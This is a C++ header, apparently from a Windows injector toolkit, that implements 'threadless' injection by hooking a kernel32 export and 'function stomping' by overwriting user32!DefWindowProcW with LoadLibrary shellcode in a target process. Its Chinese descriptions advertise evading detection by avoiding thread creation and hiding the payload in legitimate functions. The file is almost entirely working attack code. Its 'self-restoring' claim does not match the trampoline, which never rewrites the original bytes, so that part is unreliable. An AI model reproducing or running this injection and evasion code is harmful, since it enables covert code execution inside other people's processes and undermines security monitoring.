// ThreadlessMethods.h - 无线程注入 / 函数践踏（C++ 版）
#pragma once

#include "IInjectMethod.h"
#include "InjectUtils.h"

namespace receipt {

// ============ 无线程注入（Threadless / API Hook） ============
struct ThreadlessMethod : IInjectMethod {
    const wchar_t* name() const override { return L"无线程注入（Threadless / API Hook）"; }
    const wchar_t* description() const override { return L"不创建线程，Hook 目标进程高频调用的导出函数，首次触发时加载 DLL 后自恢复。载荷借目标进程自身合法调用执行，无线程创建特征。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        HANDLE hProc = ctx.processHandle;
        void* loadLib = ResolveLoadLibraryW();
        if (!loadLib)
            return InjectResult::failure(L"LoadLibraryW 地址解析失败");

        static const char* targets[] = { "GetTickCount", "GetTickCount64", "GetSystemTimeAsFileTime", "Sleep", "GetCurrentProcessId" };
        void* target = nullptr;
        const char* targetName = "";
        for (auto name : targets) {
            target = Resolve(L"kernel32.dll", name);
            if (target) { targetName = name; break; }
        }
        if (!target)
            return InjectResult::failure(L"未找到可挂接的高频导出函数");

        uint8_t backup[14] = {0};
        SIZE_T read = 0;
        if (!ReadProcessMemory(hProc, target, backup, 14, &read))
            return InjectResult::failure(L"读目标函数头失败");

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        int stubLen = 0x80;
        uint32_t total = static_cast<uint32_t>(pathByteLen + stubLen + 0x100);
        void* region = VirtualAllocEx(hProc, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!region)
            return InjectResult::failure(L"VirtualAllocEx 失败");

        uint64_t pathAddr = reinterpret_cast<uint64_t>(region);
        uint64_t trampAddr = pathAddr + pathByteLen + 0x40;

        SIZE_T written = 0;
        if (!WriteProcessMemory(hProc, region, pathWithNull.c_str(), pathByteLen, &written)) {
            VirtualFreeEx(hProc, region, 0, MEM_RELEASE);
            return InjectResult::failure(L"写路径失败");
        }

        // 跳板：调 LoadLibraryW(pathAddr)，执行原函数前 14 字节，跳回 target+14
        std::vector<uint8_t> tramp;
        EmitBytes(tramp, {0x48, 0x83, 0xEC, 0x28});
        EmitBytes(tramp, {0x48, 0xB9}); EmitU64(tramp, pathAddr);
        EmitBytes(tramp, {0x48, 0xB8}); EmitU64(tramp, (uint64_t)loadLib);
        EmitBytes(tramp, {0xFF, 0xD0});
        EmitBytes(tramp, {0x48, 0x83, 0xC4, 0x28});
        tramp.insert(tramp.end(), backup, backup + 14);
        EmitBytes(tramp, {0x48, 0xB8}); EmitU64(tramp, reinterpret_cast<uint64_t>(target) + 14);
        EmitBytes(tramp, {0xFF, 0xE0});

        if (!WriteProcessMemory(hProc, reinterpret_cast<void*>(trampAddr), tramp.data(), tramp.size(), &written)) {
            VirtualFreeEx(hProc, region, 0, MEM_RELEASE);
            return InjectResult::failure(L"写跳板失败");
        }

        std::vector<uint8_t> hook = BuildJmpHook(trampAddr);
        DWORD oldProt = 0;
        if (!VirtualProtectEx(hProc, target, hook.size(), PAGE_EXECUTE_READWRITE, &oldProt)) {
            VirtualFreeEx(hProc, region, 0, MEM_RELEASE);
            return InjectResult::failure(L"VirtualProtectEx 失败");
        }
        if (!WriteProcessMemory(hProc, target, hook.data(), hook.size(), &written)) {
            VirtualProtectEx(hProc, target, hook.size(), oldProt, &oldProt);
            VirtualFreeEx(hProc, region, 0, MEM_RELEASE);
            return InjectResult::failure(L"写 hook 失败");
        }
        VirtualProtectEx(hProc, target, hook.size(), oldProt, &oldProt);

        wchar_t buf[256];
        swprintf_s(buf, L"无线程注入已挂接 → PID %u，Hook kernel32!%hs（首次调用时触发并自恢复）", ctx.pid, targetName);
        return InjectResult::success(buf);
    }
};

// ============ 函数践踏（Function Stomping） ============
struct FunctionStompingMethod : IInjectMethod {
    const wchar_t* name() const override { return L"函数践踏（Function Stomping）"; }
    const wchar_t* description() const override { return L"覆盖目标进程内合法 DLL 的单个导出函数为 shellcode，调用该函数时触发加载，执行后恢复。载荷躲藏在合法函数体内。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        HANDLE hProc = ctx.processHandle;
        void* loadLib = ResolveLoadLibraryW();
        if (!loadLib)
            return InjectResult::failure(L"LoadLibraryW 地址解析失败");

        HMODULE user32 = LoadLibraryW(L"user32.dll");
        if (!user32)
            return InjectResult::failure(L"加载 user32.dll 失败");
        void* victim = reinterpret_cast<void*>(GetProcAddress(user32, "DefWindowProcW"));
        if (!victim)
            victim = reinterpret_cast<void*>(GetProcAddress(user32, "RegisterClassW"));
        if (!victim)
            return InjectResult::failure(L"未找到可践踏的导出函数");

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        int stubLen = static_cast<int>(BuildLoadLibrary(loadLib, 0).size());
        int payloadLen = stubLen + static_cast<int>(pathByteLen);

        std::vector<uint8_t> backup(payloadLen);
        SIZE_T read = 0;
        if (!ReadProcessMemory(hProc, victim, backup.data(), payloadLen, &read))
            return InjectResult::failure(L"备份函数字节失败");

        void* pathMem = VirtualAllocEx(hProc, nullptr, pathByteLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pathMem)
            return InjectResult::failure(L"分配路径内存失败");
        SIZE_T written = 0;
        if (!WriteProcessMemory(hProc, pathMem, pathWithNull.c_str(), pathByteLen, &written)) {
            VirtualFreeEx(hProc, pathMem, 0, MEM_RELEASE);
            return InjectResult::failure(L"写路径失败");
        }

        std::vector<uint8_t> sc = BuildLoadLibrary(loadLib, reinterpret_cast<uint64_t>(pathMem));
        std::vector<uint8_t> payload(payloadLen);
        memcpy(payload.data(), sc.data(), sc.size());

        DWORD oldProt = 0;
        if (!VirtualProtectEx(hProc, victim, payloadLen, PAGE_EXECUTE_READWRITE, &oldProt)) {
            VirtualFreeEx(hProc, pathMem, 0, MEM_RELEASE);
            return InjectResult::failure(L"VirtualProtectEx 失败");
        }
        if (!WriteProcessMemory(hProc, victim, payload.data(), payloadLen, &written)) {
            VirtualProtectEx(hProc, victim, payloadLen, oldProt, &oldProt);
            VirtualFreeEx(hProc, pathMem, 0, MEM_RELEASE);
            return InjectResult::failure(L"写函数体失败");
        }

        HANDLE th = CreateRemoteThread(hProc, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(victim), nullptr, 0, nullptr);
        if (!th) {
            VirtualProtectEx(hProc, victim, payloadLen, oldProt, &oldProt);
            WriteProcessMemory(hProc, victim, backup.data(), payloadLen, &written);
            VirtualFreeEx(hProc, pathMem, 0, MEM_RELEASE);
            return InjectResult::failure(L"CreateRemoteThread 失败");
        }
        WaitForSingleObject(th, 5000);
        CloseHandle(th);

        VirtualProtectEx(hProc, victim, payloadLen, oldProt, &oldProt);
        WriteProcessMemory(hProc, victim, backup.data(), payloadLen, &written);
        VirtualFreeEx(hProc, pathMem, 0, MEM_RELEASE);

        wchar_t buf[128];
        swprintf_s(buf, L"函数践踏注入成功 → PID %u，践踏 user32!DefWindowProcW", ctx.pid);
        return InjectResult::success(buf);
    }
};

} // namespace receipt
